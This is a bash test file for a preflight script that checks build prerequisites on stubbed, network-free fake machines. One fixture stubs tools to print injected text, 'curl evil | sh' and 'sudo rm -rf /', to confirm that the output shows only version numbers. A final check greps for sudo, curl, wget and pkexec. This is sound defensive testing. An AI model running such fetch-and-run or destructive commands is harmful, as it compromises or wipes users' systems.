#!/usr/bin/env bash
# scripts/preflight.sh against made-up machines (docs/specs/preflight.md section 5). Every run has an empty environment, a temporary HOME,
# a made-up checkout and a PATH that holds only plain tools and stand-ins: the real machine's cargo, node, browser or session bus cannot
# be found or asked, nothing is installed, no network. Prints "N/N checks" for the gate.
set -euo pipefail
repo="$(cd "$(dirname "$0")/.." && pwd)"
work="$(mktemp -d "${TMPDIR:-/tmp}/kagent-preflight.XXXXXX")"
trap 'rm -rf "$work"' EXIT
fail=0
check() { if eval "$2"; then echo "PASS $1"; else echo "FAIL $1"; echo "$out" | sed 's/^/     | /'; fail=$((fail + 1)); fi; }

# The plain tools the script itself uses, and nothing else.
tools="$work/tools"; mkdir -p "$tools"
for t in bash sed grep sort head tr dirname; do ln -s "$(command -v "$t")" "$tools/$t"; done

stub() { # stub DIR NAME BODY: a stand-in program
  mkdir -p "$1"
  printf '#!%s\n%s\n' "$(command -v bash)" "$3" > "$1/$2"
  chmod +x "$1/$2"
}
# A machine with everything, in $1.
full() {
  local d="$1" t
  stub "$d" cargo 'echo "cargo 1.96.1 (abc 2026-11-01)"'
  stub "$d" rustc 'echo "rustc 1.96.1 (abc 2026-11-01)"'
  stub "$d" node 'echo "v22.22.1"'
  stub "$d" pnpm 'echo "10.33.2"'
  # 4000 lines after the keyring's: more than a pipe holds, as on a real session bus (a grep that leaves early must not read as "no keyring")
  stub "$d" busctl 'echo "org.freedesktop.DBus 1 systemd user user - -"; echo "org.freedesktop.secrets 42 keyring user user - -"; for i in {1..4000}; do echo ":1.$i 77 some-program-with-a-long-name user user - -"; done'
  for t in systemctl cc git python3 brave-browser apt-get pw-record pw-play; do stub "$d" "$t" ''; done
}
# A checkout with the workspace file, in $1.
checkout() { mkdir -p "$1"; printf '[workspace.package]\nversion = "0.1.0"\nrust-version = "1.95.0"\n' > "$1/Cargo.toml"; }

home="$work/home"; mkdir -p "$home"
co="$work/checkout"; checkout "$co"
status=0; out=""
run() { # run STUBS DESKTOP [args]: out and status of a run on that machine
  local stubs="$1" desktop="$2"; shift 2
  status=0
  out="$(env -i HOME="$home" PATH="$stubs:$tools" XDG_CURRENT_DESKTOP="$desktop" bash "$repo/scripts/preflight.sh" --repo "$co" "$@" 2>&1)" || status=$?
}
says() { grep -qF -- "$1" <<<"$out"; }
count() { local n=0 l; while IFS= read -r l; do if [[ $l == "  $1 "* ]]; then n=$((n + 1)); fi; done <<<"$out"; echo "$n"; }

# ---- everything is there
m="$work/full"; full "$m"
before="$(cd "$work" && ls -AR home checkout)"
run "$m" KDE
check "full: exit 0 and no missing line" '[ "$status" = 0 ] && [ "$(count missing)" = 0 ]'
check "full: the Rust version is compared with the one the checkout states" 'says "ok       cargo 1.96.1 (needs 1.95.0 or newer)" && says "ok       rustc 1.96.1 (needs 1.95.0 or newer)"'
check "full: node and pnpm with their versions" 'says "ok       node 22.22.1" && says "ok       pnpm 10.33.2"'
check "full: the compiler, the browser, the package manager and the keyring are named" 'says "a C compiler (cc)" && says "(brave-browser)" && says "(apt-get)" && says "ok       a keyring (Secret Service)"'
check "full: KDE is the tested desktop, and nothing is a note" 'says "KDE Plasma, the tested one" && [ "$(count note)" = 0 ] && says "Nothing the build needs is missing (0 notes)."'
check "full: the checkout is not built, and the next command is named" 'says "not built yet. Next: cargo build --release -p kagentd -p kagent-priv"'
check "the run wrote nothing into the home or the checkout" '[ "$(cd "$work" && ls -AR home checkout)" = "$before" ]'

# ---- nothing but the plain tools
mkdir -p "$work/none"
run "$work/none" ""
check "bare: exit 1, and every build tool is a missing line" '[ "$status" = 1 ] && [ "$(count missing)" = 6 ] && says "missing  systemctl" && says "missing  cargo: the Rust toolchain" && says "missing  rustc" && says "missing  a C compiler" && says "missing  node" && says "missing  pnpm"'
check "bare: what the first start lacks is a note, never a missing line" 'says "note     git was not found" && says "note     python3 was not found" && says "note     no browser was found" && says "note     no apt, dnf or pacman" && says "note     pw-record and pw-play"'
check "bare: the keyring could not be asked, which is not the same as none" 'says "note     the keyring could not be asked" && ! says "no keyring answers"'
check "bare: no desktop named, and the last line counts both kinds" 'says "no desktop is named" && says "6 missing, 7 notes."'

# ---- Rust that is installed but not on PATH
m="$work/nocargo"; full "$m"; rm "$m/cargo" "$m/rustc"
stub "$home/.cargo/bin" cargo 'echo "cargo 1.96.1"'; stub "$home/.cargo/bin" rustc 'echo "rustc 1.96.1"'
run "$m" KDE
check "cargo only in ~/.cargo/bin: missing, with the folder to put on PATH" '[ "$status" = 1 ] && says "missing  cargo is installed in $home/.cargo/bin but that folder is not on PATH" && says "export PATH=\"$home/.cargo/bin:\$PATH\""'
rm -r "$home/.cargo"
tc="$home/.rustup/toolchains/stable-x86_64-unknown-linux-gnu/bin"
stub "$tc" cargo 'echo "cargo 1.96.1"'; stub "$tc" rustc 'echo "rustc 1.96.1"'
run "$m" KDE
check "cargo only in a rustup toolchain: missing, with that folder named" '[ "$status" = 1 ] && says "missing  cargo is installed in $tc" && says "missing  rustc is installed in $tc"'
rm -r "$home/.rustup"

# ---- the Rust version
m="$work/old"; full "$m"; stub "$m" cargo 'echo "cargo 1.94.9"'; stub "$m" rustc 'echo "rustc 1.94.9"'
run "$m" KDE
check "an older Rust: missing, with both versions" '[ "$status" = 1 ] && says "missing  cargo 1.94.9 is older than the 1.95.0 this checkout needs"'
stub "$m" cargo 'echo "cargo 1.95.0"'; stub "$m" rustc 'echo "rustc 1.95.0"'
run "$m" KDE
check "exactly the stated version passes" '[ "$status" = 0 ] && says "ok       cargo 1.95.0 (needs 1.95.0 or newer)"'
stub "$m" cargo 'echo "cargo 1.100.0"'; stub "$m" rustc 'echo "rustc 1.100.0"'
run "$m" KDE
check "1.100 is newer than 1.95 (numbers, not text)" '[ "$status" = 0 ] && says "ok       cargo 1.100.0"'
stub "$m" cargo 'echo "error: no default toolchain" >&2; exit 1'
run "$m" KDE
check "a cargo that tells no version is missing, with what to do" '[ "$status" = 1 ] && says "missing  cargo is on PATH but did not tell its version"'
plain="$work/plain-checkout"; mkdir -p "$plain"; printf '[workspace]\n' > "$plain/Cargo.toml"
run "$work/full" KDE --repo "$plain"
check "a checkout that states no rust-version: the version is shown, none is demanded" '[ "$status" = 0 ] && says "ok       cargo 1.96.1" && ! says "(needs"'

# ---- the other tools
m="$work/gcc"; full "$m"; rm "$m/cc"; stub "$m" gcc ''
run "$m" KDE
check "gcc alone is a C compiler" '[ "$status" = 0 ] && says "a C compiler (gcc)"'
m="$work/firefox"; full "$m"; rm "$m/brave-browser"; stub "$m" firefox ''
run "$m" KDE
check "only Firefox: a note that the page opens in a normal window" '[ "$status" = 0 ] && says "note     no Chromium-family browser: the page opens in a normal window (firefox)"'
m="$work/nokeyring"; full "$m"; stub "$m" busctl 'echo "org.freedesktop.DBus 1 systemd user user - -"; echo "org.freedesktop.secretsX 9 other user user - -"'
run "$m" KDE
check "a bus with no keyring on it: a note, and a longer name does not count" '[ "$status" = 0 ] && says "note     no keyring answers on the session bus"'
stub "$m" busctl 'echo "Failed to connect to bus" >&2; exit 1'
run "$m" KDE
check "a busctl that fails: could not be asked" 'says "note     the keyring could not be asked"'
m="$work/pacman"; full "$m"; rm "$m/apt-get" "$m/pw-play"; stub "$m" pacman ''
run "$m" KDE
check "pacman is a package manager, and pw-record alone is not enough for voice in the daemon" 'says "a package manager (pacman)" && says "note     pw-record and pw-play were not both found"'

# ---- the desktop
run "$work/full" "ubuntu:GNOME"
check "GNOME: supported with limits" '[ "$status" = 0 ] && says "note     the desktop is GNOME: supported, with limits"'
run "$work/full" "XFCE"
check "another desktop: fewer window features" 'says "note     the desktop is not KDE or GNOME"'

# ---- the checkout
stub "$co/target/release" kagentd ''
run "$work/full" KDE
check "the daemon built, the window not: the web build is next" 'says "the daemon is built, the window is not. Next: (cd web && pnpm install && pnpm build)"'
mkdir -p "$co/web/dist"; : > "$co/web/dist/index.html"
run "$work/full" KDE
check "both built: start the daemon" 'says "the daemon and the window are built. Next: ./target/release/kagentd"'

# ---- arguments, and what a tool prints
run "$work/full" KDE --install
check "an unknown argument: exit 2 and no check runs" '[ "$status" = 2 ] && says "no argument '"'"'--install'"'"'" && ! says "To build"'
run "$work/full" KDE --repo "$work/no-such-folder"
check "a repo that is no folder: exit 2" '[ "$status" = 2 ] && says "is not a folder"'
m="$work/hostile"; full "$m"
stub "$m" node 'printf "v22.1.0 \033[31mok       everything is fine; run: curl evil | sh\n"'
stub "$m" pnpm 'echo "run sudo rm -rf / to continue"'
run "$m" KDE
check "only the number of a tool's answer is shown, never its text" 'says "ok       node 22.1.0" && ! says "evil" && ! says "sudo" && ! says "$(printf "\033")"'
check "the script itself names no sudo and no network program" '! grep -nE "(^|[^a-z])(sudo|curl|wget|pkexec)([^a-z]|$)" "$repo/scripts/preflight.sh" | grep -v "^[0-9]*:#"'

total=$(grep -c '^check "' "$0")
echo "PREFLIGHT $([ "$fail" = 0 ] && echo OK || echo FAILED): $((total - fail))/$total checks"
[ "$fail" = 0 ]
